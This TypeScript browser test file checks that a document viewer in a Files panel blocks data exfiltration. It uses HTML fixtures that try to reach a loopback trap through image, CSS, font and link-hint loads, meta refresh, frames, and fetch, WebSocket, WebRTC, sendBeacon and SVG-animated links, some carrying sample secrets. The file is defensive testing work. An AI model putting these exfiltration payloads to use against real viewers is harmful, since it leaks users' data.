// C4 negative exfiltration proof for the Files panel document viewer, in a real Chromium. Each fixture tries one way
// out of the viewed document toward a loopback trap (src/test/exfilTrapCommands.ts): declarative loads (image, CSS,
// fonts, SVG, poster, link hints, meta refresh, frames, objects) and the scripted ones (fetch, WebSocket, WebRTC STUN,
// sendBeacon, navigation, popup). Every fixture is delivered both as a host asset URL (with the host's HTML_CSP
// headers) and as a blob: URL (hosted web over Pen and draft attachments, which never get HTML_CSP). The trap must
// see exactly 0 TCP connections and 0 UDP datagrams, and the viewer must count the blocked external URLs
// (data-doc-viewer-blocked-count). A probe inside the viewer frame proves the network APIs are frozen, a late load is
// still blocked and counted, and the document's own text rendered.
import { act } from "react";
import { createRoot } from "react-dom/client";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { commands } from "vitest/browser";
import { V1I18n } from "../../i18n.tsx";
import { BrowserDocumentFrame } from "./BrowserDocumentFrame.tsx";

declare module "vitest/browser" {
  interface BrowserCommands {
    startExfilTrap: () => Promise<{ readonly tcpPort: number; readonly udpPort: number }>;
    serveExfilFixture: (name: string, html: string) => Promise<string>;
    readExfilTrap: () => Promise<{ readonly tcp: number; readonly udp: number; readonly lines: readonly string[] }>;
    resetExfilTrap: () => Promise<void>;
    stopExfilTrap: () => Promise<void>;
    probeDocViewer: (trapUrl: string) => Promise<{
      readonly origin: string;
      readonly text: string;
      readonly apis: Readonly<Record<string, string>>;
      readonly links: readonly (string | null)[];
    } | null>;
    clickInDocViewer: (selector: string) => Promise<boolean>;
  }
}

(globalThis as Record<string, unknown>).IS_REACT_ACT_ENVIRONMENT = true;

/** Long enough for ICE gathering, a meta refresh and a navigation to reach the trap if anything lets them out. */
const SETTLE_MS = 2500;

let ports: { readonly tcpPort: number; readonly udpPort: number };
let cleanup: (() => void) | null = null;

beforeAll(async () => {
  ports = await commands.startExfilTrap();
});
afterEach(() => {
  cleanup?.();
  cleanup = null;
});
afterAll(async () => {
  await commands.stopExfilTrap();
});

const trapUrl = () => "http://127.0.0.1:" + ports.tcpPort;

/** name -> [document, distinct external URLs the viewer must count as blocked, whether it removes document scripts]. */
function fixtures(): Record<string, readonly [string, number, boolean]> {
  const http = trapUrl();
  const doc = (head: string, body: string) =>
    "<!doctype html><html><head><title>Report</title>" + head + "</head><body><h1>Quarterly report</h1>" + body + "</body></html>";
  const script = (code: string) => doc("", "<script>" + code + "</script>");
  return {
    // Declarative: no script needed.
    image: [doc("", '<img src="' + http + '/pixel.png" alt="pixel">'), 1, false],
    "css-background": [doc("", '<div style="width:10px;height:10px;background:url(' + http + '/bg.png)"></div>'), 1, false],
    "css-import": [doc("<style>@import url(" + http + "/theme.css);</style>", "<p>styled</p>"), 1, false],
    "font-face": [
      doc("<style>@font-face{font-family:Trap;src:url(" + http + "/trap.woff2)}p{font-family:Trap}</style>", "<p>text</p>"),
      1,
      false,
    ],
    "svg-image": [doc("", '<svg width="10" height="10"><image href="' + http + '/svg.png" width="10" height="10"/></svg>'), 1, false],
    "video-poster": [doc("", '<video poster="' + http + '/poster.png" width="10" height="10"></video>'), 1, false],
    "link-stylesheet": [doc('<link rel="stylesheet" href="' + http + '/sheet.css">', ""), 1, false],
    "link-icon": [doc('<link rel="icon" href="' + http + '/favicon.ico">', ""), 1, false],
    preconnect: [doc('<link rel="preconnect" href="' + http + '/"><link rel="dns-prefetch" href="' + http + '/">', ""), 1, false],
    // A rel that also says stylesheet: each token acts on its own, and resource hints and prerender run outside CSP.
    "stylesheet-prerender": [doc('<link rel="stylesheet prerender" href="' + http + '/leak?secret=hunter2">', ""), 1, false],
    "stylesheet-hints": [
      doc(
        '<link rel="stylesheet preconnect" href="' + http + '/a"><link rel="STYLESHEET DNS-PREFETCH" href="' + http + '/b">' +
          '<link rel="stylesheet prefetch" href="' + http + '/c"><link rel="stylesheet preload" as="style" href="' + http + '/d">',
        "",
      ),
      4,
      false,
    ],
    refresh: [doc('<meta http-equiv="refresh" content="0;url=' + http + '/refresh">', ""), 1, false],
    iframe: [doc("", '<iframe src="' + http + '/frame.html"></iframe>'), 1, false],
    object: [doc("", '<object data="' + http + '/object.bin"></object>'), 1, false],
    // Scripted (the blueprint's fetch / WebSocket / RTCPeerConnection set and its siblings).
    fetch: [script('fetch("' + http + '/fetch").catch(function () {});'), 0, true],
    websocket: [script('try { new WebSocket("ws://127.0.0.1:' + ports.tcpPort + '/socket"); } catch (e) {}'), 0, true],
    webrtc: [
      script(
        'try { var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:' +
          ports.udpPort +
          '" }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); } catch (e) {}',
      ),
      0,
      true,
    ],
    beacon: [script('navigator.sendBeacon("' + http + '/beacon", "secret");'), 0, true],
    navigation: [script('location.href = "' + http + '/navigate";'), 0, true],
    popup: [script('window.open("' + http + '/popup");'), 0, true],
    combined: [
      doc(
        "",
        '<img src="' +
          http +
          '/pixel.png" alt="pixel"><script>fetch("' +
          http +
          '/fetch").catch(function () {}); try { new WebSocket("ws://127.0.0.1:' +
          ports.tcpPort +
          '/socket"); } catch (e) {} try { new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:' +
          ports.udpPort +
          '" }] }).createDataChannel("x"); } catch (e) {}</script>',
      ),
      // The blueprint's img + fetch + WebSocket + RTCPeerConnection page: the image is the one blocked load.
      1,
      true,
    ],
  };
}

async function deliver(kind: "asset" | "blob", name: string, html: string): Promise<string> {
  if (kind === "asset") return commands.serveExfilFixture(name, html);
  return URL.createObjectURL(new Blob([html], { type: "text/html" }));
}

async function mount(src: string, title: string): Promise<HTMLElement> {
  const host = document.createElement("div");
  host.style.cssText = "display:flex;flex-direction:column;width:800px;height:600px";
  document.body.append(host);
  const root = createRoot(host);
  await act(async () => {
    root.render(
      <V1I18n>
        <BrowserDocumentFrame src={src} title={title} pdf={false} />
      </V1I18n>,
    );
  });
  cleanup = () => {
    act(() => root.unmount());
    host.remove();
  };
  return host;
}

function blockedCount(host: HTMLElement): number | null {
  const value = host.querySelector("[data-doc-viewer-blocked-count]")?.getAttribute("data-doc-viewer-blocked-count");
  return value === null || value === undefined ? null : Number(value);
}

type DocViewerProbeResult = NonNullable<Awaited<ReturnType<typeof commands.probeDocViewer>>>;

async function waitForDocViewerProbe(): Promise<DocViewerProbeResult> {
  const result: { value: DocViewerProbeResult | null } = { value: null };
  await expect
    .poll(
      async () => {
        result.value = await commands.probeDocViewer(trapUrl());
        return result.value !== null;
      },
      { timeout: 15_000 },
    )
    .toBe(true);
  if (result.value === null) throw new Error("expected document viewer probe result");
  return result.value;
}

const FIXTURE_NAMES = [
  "image",
  "css-background",
  "css-import",
  "font-face",
  "svg-image",
  "video-poster",
  "link-stylesheet",
  "link-icon",
  "preconnect",
  "stylesheet-prerender",
  "stylesheet-hints",
  "refresh",
  "iframe",
  "object",
  "fetch",
  "websocket",
  "webrtc",
  "beacon",
  "navigation",
  "popup",
  "combined",
] as const;

describe("Files panel document viewer: zero exfiltration", () => {
  for (const kind of ["asset", "blob"] as const) {
    for (const name of FIXTURE_NAMES) {
      it(kind + " " + name + ": sends nothing to the trap and counts what it blocked", async () => {
        await commands.resetExfilTrap();
        const fixture = fixtures()[name];
        if (fixture === undefined) throw new Error("missing fixture " + name);
        const [html, expected, scriptsOff] = fixture;
        const host = await mount(await deliver(kind, name, html), name);
        // discipline-allow: test-fixed-sleep proving absence: nothing may reach the trap within the window, so no event to poll
        await new Promise((resolve) => setTimeout(resolve, SETTLE_MS));
        const reading = await commands.readExfilTrap();
        expect({ tcp: reading.tcp, udp: reading.udp, lines: reading.lines }).toEqual({ tcp: 0, udp: 0, lines: [] });
        await expect.poll(() => blockedCount(host), { timeout: 5000 }).toBe(expected);
        expect(host.querySelector("[data-doc-viewer-scripts-off]") !== null, "scripts-off notice").toBe(scriptsOff);
        if (expected > 0) expect(host.querySelector("[data-doc-viewer-blocked-badge]")?.textContent).toContain(String(expected));
      });
    }
  }

  it("freezes the network APIs inside the viewer, still blocks and counts a late load, and renders the document", async () => {
    await commands.resetExfilTrap();
    const src = await commands.serveExfilFixture(
      "benign",
      "<!doctype html><html><body><h1>Quarterly report</h1><p>Revenue grew.</p><script>document.title = 'ran';</script></body></html>",
    );
    const host = await mount(src, "benign");
    // The count starts at 0 before the shell frame exists; the scripts-off notice comes from the shell's report after it
    // rendered the document, so only then is there a viewer frame to probe (and the probe's one late load to count).
    await expect.poll(() => host.querySelector("[data-doc-viewer-scripts-off]") !== null, { timeout: 10_000 }).toBe(true);
    expect(blockedCount(host)).toBe(0);
    const probe = await waitForDocViewerProbe();
    expect(probe.origin).toBe("null");
    expect(probe.text).toContain("Revenue grew.");
    for (const api of ["RTCPeerConnection", "webkitRTCPeerConnection", "RTCDataChannel", "fetch", "WebSocket", "XMLHttpRequest", "EventSource", "Worker", "open", "sendBeacon"]) {
      expect(probe.apis[api], api).toBe("undefined");
    }
    await expect.poll(() => blockedCount(host), { timeout: 5000 }).toBe(1);
    // discipline-allow: test-fixed-sleep proving absence: the late load must not reach the trap afterwards either
    await new Promise((resolve) => setTimeout(resolve, 500));
    const reading = await commands.readExfilTrap();
    expect({ tcp: reading.tcp, udp: reading.udp }).toEqual({ tcp: 0, udp: 0 });
    expect(host.querySelector("[data-doc-viewer-scripts-off]")).not.toBeNull();
  }, 30_000);

  it("never lets a clicked link navigate the viewer, even one whose href an SVG animation rewrites", async () => {
    await commands.resetExfilTrap();
    const http = trapUrl();
    const src = await commands.serveExfilFixture(
      "smil",
      "<!doctype html><html><body><p>Animated link.</p>" +
        '<svg width="200" height="60"><a id="go" href="#x"><set attributeName="href" to="' + http + '/smil?secret=1"/>' +
        '<rect width="200" height="60" fill="#888"/></a></svg>' +
        '<p id="x">Target</p><a id="plain" href="' + http + '/plain?secret=2">plain</a></body></html>',
    );
    // The app's own link flow ends in window.open here (no desktop bridge): record it instead of opening a tab.
    const opened: string[] = [];
    const realOpen = window.open;
    window.open = ((url?: string | URL) => {
      opened.push(String(url));
      return null;
    }) as typeof window.open;
    try {
      const host = await mount(src, "smil");
      await expect.poll(async () => (await commands.probeDocViewer(trapUrl()))?.text ?? "", { timeout: 15_000 }).toContain("Animated link.");
      await commands.resetExfilTrap();
      // The animated link is a fragment link to the viewer: it scrolls, it never navigates the frame.
      expect(await commands.clickInDocViewer("#go")).toBe(true);
      // discipline-allow: test-fixed-sleep proving absence: a navigation away must not reach the trap within the window
      await new Promise((resolve) => setTimeout(resolve, 1500));
      expect(opened).toEqual([]);
      // A plain external link goes to the app's link flow (the person's click), never through the frame.
      expect(await commands.clickInDocViewer("#plain")).toBe(true);
      await expect.poll(() => opened, { timeout: 5000 }).toEqual([http + "/plain?secret=2"]);
      const reading = await commands.readExfilTrap();
      expect({ tcp: reading.tcp, udp: reading.udp, lines: reading.lines }).toEqual({ tcp: 0, udp: 0, lines: [] });
      expect(host.querySelector("iframe")).not.toBeNull();
      expect((await commands.probeDocViewer(trapUrl()))?.text).toContain("Animated link.");
    } finally {
      window.open = realOpen;
    }
  }, 30_000);

  it(
    "keeps only plain stylesheet links in the viewed document",
    async () => {
      const http = trapUrl();
      const src = await commands.serveExfilFixture(
        "links",
        "<!doctype html><html><head>" +
          ["stylesheet", "stylesheet prerender", "Stylesheet Preconnect", "stylesheet\tdns-prefetch", "alternate stylesheet", "icon stylesheet"]
            .map((rel, index) => '<link rel="' + rel + '" href="' + http + "/l" + index + '.css">')
            .join("") +
          "</head><body><p>Linked report.</p></body></html>",
      );
      const host = await mount(src, "links");
      await expect.poll(() => blockedCount(host), { timeout: 10_000 }).toBe(6);
      const probe = await waitForDocViewerProbe();
      expect(probe.links).toEqual(["stylesheet"]);
      expect(probe.text).toContain("Linked report.");
    },
    30_000,
  );
});
